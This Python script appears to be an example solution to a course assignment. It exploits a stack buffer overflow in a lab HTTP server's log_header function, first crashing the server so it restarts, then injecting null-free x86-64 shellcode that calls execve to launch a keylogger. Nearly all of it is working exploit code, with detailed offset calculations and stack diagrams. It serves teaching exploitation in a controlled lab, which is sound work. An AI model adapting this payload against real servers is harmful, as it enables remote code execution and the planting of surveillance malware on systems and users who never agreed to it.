#!/bin/python3

# NOTES
#  - !! Make sure you explain every step in the script with comments: what does each command do, what does each hex string represent, etc.
#  - You can use Python or Bash, both have their (dis)adventages
#    With Bash, you can easily use command line tools (e.g., nc, nasm)
#    With Python, it is easier to perform complex operations on intermediate data
#    In python, you can use Keystone to assemble code (https://www.keystone-engine.org/#2-tutorial-for-python-language) (pip install keystone-engine --break-system-packages)

from keystone import Ks, KS_ARCH_X86, KS_MODE_64
import sys

''' Information in README
This exploit injects a payload into a user facing buffer in the log_header function and exploits a buffer overflow vulnerability in the same buffer to overwrite the return address.
The payload contains shell code, data for the shell code, and a new return address pointing to the injected shell code.
The shell code launches ./keylogger using the 'execve' system call.
There is no data in between the input buffer and the return address that could disrupt our attack (e.g., if corrupted data could crash the victim program before it reaches to the injected shell code).

[Challenges & Decisions]
1. 'execve' takes three pointers as arguments: char* filename, char* argv[], and char* envp[].
   In this example solution, we put these argument values inside our injected data in the input buffer.
   To create pointers to these argument values, we need to know their stack addresses, either absolute or relative wrt some known anchor (e.g., a register that already contains a pointer to the stack).
   We cannot use the pointer in 'rbp' as an anchor because the log_header function ended with 'pop rbp; ret' so 'rbp' now contains our injected garbage.
   Possible options include:
     1. relative addessing wrt the current 'rsp'
     2. absolute addresses
     3. using a left-over pointer in registers or memory pointing into the stack frame
     ...
   Option 1 is the easiest and cleanest method.
   Alternative:
     As you have discovered during the labs about ROP, ROPGadget puts the arguments inside the .data section instead of the input buffer.
     When ASLR is disabled, the location of the .data section is known beforehand, thus eliminating cumbersome calculations using 'rsp' values.
     In this example, we choose to showcase the 'rsp'-relative calculations.

2. The injected return address has to be an absolute address pointing to the injected shell code on the stack.
This is hard to forge because each socket connection runs in a different thread with a different stack location (=> the input buffer, and thus our injected shell code, has a different memory location in each connection).
ASLR, however, is disabled for this scenario, so it is theoretically possible to know the stack base at the Nth connection by simply simulating it in a replicated execution environment.
Even then, it still remains hard to know N during our attack.
We will leverage the auto-restart loop of the victim application, and the given assumption that the server is idle most of the time:
  - first, inject a payload that will crash the server (e.g., by injecting 0xffffffffffffffff as return address)
  - wait for the server to restart
  - perform the attack with N = 1 (we can get the location of the stack buffer for the first connection using GDB in our replicated execution environment)

3. The HTTP request header is copied as a string (%s format specifier) into the input buffer using 'sprintf'.
Our injected payload, therefore, cannot include null bytes as these would act as a string terminator.
'sprintf' would then only copy the content leading up to the null byte into the buffer.
We construct our payload to not include any null bytes and resort to run-time creation of null bytes (by the shell code) if required.

[Injected Payload Structure]
"GET /data.txt HTTP/1.1\r\n"  # 24 bytes, to create a valid request that is not discarded early on by the victim server
"./keylogger"                 # 11 bytes, first 'execve' argument (filename)
"12345678"                    # 8 bytes, placeholder for a NULL pointer (= 8 byte) which functions as a null byte to terminate the "./keylogger" string, AND as the empty 'argv' and 'envp' array
<shell_code>
"qq..."                       # padding
<new_return_address>          # pointer to the first byte of the shell code
"\r\n\r\n"                    # to create a valid HTTP request
'''

# !!details about offset calculations: see stack representation at the bottom!!

from keystone import *
from pwn import *

### CONFIGS ###
server_addr = "localhost"
port = 8080
original_rbp = 0x7ffff73fe9d0 # 0x7ffff7608a00 # The rbp value for a normal execution of log_header when N = 1 (get this with GDB)
input_buffer_rbp_offset = 0x250 # The input buffer starts at original_rbp-0x250 (see disassembly)
input_buffer_prefix_len = 49 # The server already adds 49 bytes at the start of the input buffer ("== Request from"...)
message_prefix = b"GET /data.txt HTTP/1.1\r\n" # Start of the valid HTTP request
message_prefix_len = len(message_prefix)


# Wait to copy the keylogger binary to the remote machine (allowed in scenario 1)
# For example, with scp (see assignment)
input("Copy the 'keylogger' binary to 'server_data'. Input anything to continue...")


### CREATE THE CRASH PAYLOAD ###
crash_payload = message_prefix
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(crash_payload) # Extra 8 bytes to account for the caller's rbp
crash_payload += b"q" * padding_size # Add padding to reach the location of the return address
crash_payload += 0xffffffffffffffff.to_bytes(8, "little") # Add the new return address (little endian)
crash_payload += b"\r\n\r\n"


### CREATE THE ATTACK PAYLOAD ###
keylogger = b"./keylogger"
placeholder = b"12345678"
keylogger_len = len(keylogger)
placeholder_len = len(placeholder)
# The offset of our injected payload wrt the 'rsp' after entering the shell code
payload_to_rsp_offset = 0x10 + input_buffer_rbp_offset - input_buffer_prefix_len - message_prefix_len
shell_code=f"""
  # Setup execve args
  # Note: when launching a program from a shell, the first command line argument in argv is the command invocation that launched the program.
  # If you do not follow this convention (like in this example), make sure your keylogger starts processing the program arguments starting at index 0 instead of 1!
  lea rdi, [rsp-{payload_to_rsp_offset}] # Ptr to injected "./keylogger" string
  lea rsi, [rsp-{payload_to_rsp_offset - keylogger_len}] # Argv: ptr to placeholder (future NULL ptr to denote an empty array)
  lea rdx, [rsp-{payload_to_rsp_offset - keylogger_len}] # Envp: we can use the same array as for argv as they are both empty
  # Put a NULL ptr in the placeholder at run time
  xor rax, rax
  mov [rdx], rax
  # Perform the execve syscall
  mov al, 59
  syscall
"""

# Assemble the shell code
ks = Ks(KS_ARCH_X86, KS_MODE_64)
encoding, _ = ks.asm(shell_code)

# Build the payload
sc1_exploit = message_prefix
sc1_exploit += keylogger + placeholder # Add the argument values
sc1_exploit += bytes(encoding) # Add assembled shell code
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(sc1_exploit)
sc1_exploit += b"q" * padding_size
new_retaddr = original_rbp - input_buffer_rbp_offset + input_buffer_prefix_len + message_prefix_len + keylogger_len + placeholder_len # The new (absolute) return address points to the first byte of the shell code
sc1_exploit += new_retaddr.to_bytes((new_retaddr.bit_length() + 7) // 8, byteorder = "little") # Add the new little endian return address without trailing null bytes
sc1_exploit += b"\r\n\r\n"

# Check for \0 bytes bcs we cannot inject those in this scenario
if 0 in sc1_exploit:
  print("The payload contains null bytes. Rewrite it to eliminate them!")
  sys.exit(0)


### PERFORM THE ATTACK ###
r = remote(server_addr, port)
r.send(crash_payload) # Send crash payload
r.interactive()        # lets you see any last output before hang
#sys.exit()
# You can read the response using `r.recv()` or `r.recvall()`
print(r.recvall())
sleep(2) # Let the server restart
remote(server_addr, port).send(sc1_exploit) # Send attack payload


# Details for 'payload_to_rsp_offset':
#
# Stack representation BEFORE shell code injecting:
#
#                                                      ┌> original_rbp             ┌> start of vulnerable input buffer
#                                                      |                           |
#                                          |<---0x10-->|<---------0x250----------->|
# Stack: <HIGH ADDRESSES> =|======<1>======|retaddr|<2>|===========<3>=============| <LOW ADDRESSES>  (stack grow direction -->)
#                                          |           |=<5>=|=========<4>=========|
#                                          |                 |==<6>==|==<7>=|==<8>=|
#                                          |                         |<-24->|<-49->|
#                                          |                         └> start of injected payload
#                                          |                         |
# The stack RIGHT AFTER return to the injected shell code:           |
#                                          |                         |
#                                     rsp <┐   ┌------points to------┐
#                                          |   |                     v
# Stack: <HIGH ADDRESSES> =|======<1>======|retaddr|padding|shellcode|... <LOW ADDRESSES>  (stack grow direction -->)
#                                          |<-payload_to_rsp_offset->|
#
# Legend:
#   <--XX-->: size notation
#   ==<X>==: stack data
#     <1>: caller stack frame
#     <2>: the caller's spilled rbp
#     <3>: log_header stack frame
#     <4>: vulnerable buffer
#     <5>: callee-saved register and other local variables
#     <6>: rest of request header
#     <7>: message_prefix ("GET /data.txt HTTP/1.1\r\n")
#     <8>: input_buffer_prefix ("== Request from"...)
